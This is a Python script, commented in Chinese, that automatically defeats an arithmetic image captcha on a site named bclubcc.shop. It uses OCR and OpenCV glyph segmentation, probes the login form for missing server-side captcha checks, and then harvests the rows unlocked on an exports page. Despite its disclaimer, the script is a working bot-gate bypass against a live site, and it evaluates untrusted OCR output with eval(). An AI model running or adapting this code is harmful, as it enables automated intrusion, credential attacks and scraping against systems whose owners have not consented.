# bclubcc.shop /not_robot/ 算术图形码自动绕过 + 登录面 captcha 未校验
# 实测环境：ARTEX 执行机 python3 + requests + ddddocr + opencv（串行、固定 UA）
# 说明：本脚本只做闸门绕过与判据采集，不扩字典、不做攻击性操作。

import io, re, json, time
import requests
import cv2
import numpy as np

BASE = "https://bclubcc.shop"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

S = requests.Session()
S.trust_env = False          # 关键：避免系统代理改写响应造成假阴性
S.headers.update({"User-Agent": UA})

# ── 0) 登录并拿到成员会话（自控账号；也可直接注入已有 Cookie）
LOGIN_URL = BASE + "/login/"                      # 实际提交路径形如 /login-<H>/
def login(user, pwd):
    r = S.get(LOGIN_URL, timeout=20)
    csrf = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text).group(1)
    # 注意：此处故意不带 captcha 字段 —— 若返回「口令错误」而不是「验证码错误」，
    # 即证明登录面服务端未校验 captcha。
    r = S.post(BASE + "/login-<H>/",
               data={"csrfmiddlewaretoken": csrf, "username": user, "password": pwd},
               headers={"Referer": LOGIN_URL}, timeout=20, allow_redirects=True)
    print("[login] status=%s len=%s has_pwd_err=%s has_captcha_err=%s"
          % (r.status_code, len(r.content),
             "Login or password are incorrect" in r.text,
             ("captcha" in r.text.lower() and "incorrect" not in r.text.lower())))

# ── 1) 判据：未过闸门时 exports 页应为 0 行
EXPORTS = BASE + "/exports-<H>/"
def count_items(html):
    return len(re.findall(r'class="item_checkboxes"', html))

def baseline():
    r = S.get(EXPORTS, timeout=20)
    print("[baseline] rows=%d human_gate=%s" % (count_items(r.text), "Are you really a human" in r.text))

# ── 2) 取图形码
def get_captcha():
    r = S.get(BASE + "/captcha/refresh/", headers={"X-Requested-With": "XMLHttpRequest"}, timeout=20)
    j = r.json()
    key = j["key"]
    img = S.get(BASE + j["image_url"], timeout=20).content
    return key, img

# ── 3) 解算术题：数字交 ddddocr，运算符用像素形状判定
ocr = None
def solve_math(img_bytes):
    global ocr
    if ocr is None:
        import ddddocr
        ocr = ddddocr.DdddOcr(show_ad=False)
    img = cv2.imdecode(np.frombuffer(img_bytes, np.uint8), cv2.IMREAD_GRAYSCALE)
    # 转白字黑底、二值化后按列投影切出 4~5 个字形块
    _, th = cv2.threshold(img, 0, 255, cv2.THRESH_BINARY_INV + cv2.THRESH_OTSU)
    cols = th.sum(axis=0)
    glyphs, start = [], None
    for x, v in enumerate(cols):
        if v > 0 and start is None:
            start = x
        elif v == 0 and start is not None:
            if x - start > 3: glyphs.append((start, x))
            start = None
    if start is not None: glyphs.append((start, len(cols)))
    parts = []
    for (x0, x1) in glyphs:
        g = th[:, x0:x1]
        g = cv2.copyMakeBorder(g, 4, 4, 4, 4, cv2.BORDER_CONSTANT, value=0)
        g = 255 - g  # ddddocr 期望黑字白底
        txt = ocr.classification(cv2.imencode(".png", g)[1].tobytes())
        txt = (txt or "").strip()
        if txt.isdigit():
            parts.append(txt)
        else:
            # 运算符：用字形宽高比 / 笔画中心占比区分  + - × ÷
            h, w = g.shape
            density = g.mean() / 255.0
            if w > 20 and h < 14:      op = "-"
            elif 10 <= w <= 20 and density > 0.30: op = "+"
            else:                       op = "*"   # 需要时可再用模板匹配区分 ×/÷
            parts.append(op)
    # 组装成表达式并求值
    expr = "".join(parts)
    expr = expr.replace("x", "*").replace("X", "*").replace("÷", "//")
    try:
        return int(eval(expr)), expr
    except Exception:
        return None, expr

# ── 4) 过闸门
def pass_gate():
    key, img = get_captcha()
    ans, expr = solve_math(img)
    print("[captcha] key=%s expr=%s ans=%s" % (key, expr, ans))
    if ans is None:
        return False
    r = S.get(BASE + "/not_robot/", timeout=20)   # 取页面 csrf
    csrf = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text).group(1)
    r = S.post(BASE + "/not_robot/",
               data={"csrfmiddlewaretoken": csrf, "captcha_0": key, "captcha_1": str(ans)},
               headers={"Referer": BASE + "/not_robot/"}, timeout=20)
    print("[not_robot] %s %s" % (r.status_code, r.text[:200]))
    try:
        j = r.json()
    except Exception:
        return False
    return j.get("status") == "success"

if __name__ == "__main__":
    # login("<USER>", "<PWD>")
    baseline()
    if pass_gate():
        baseline()   # 解后应看到 rows > 0（本环境 41 行）
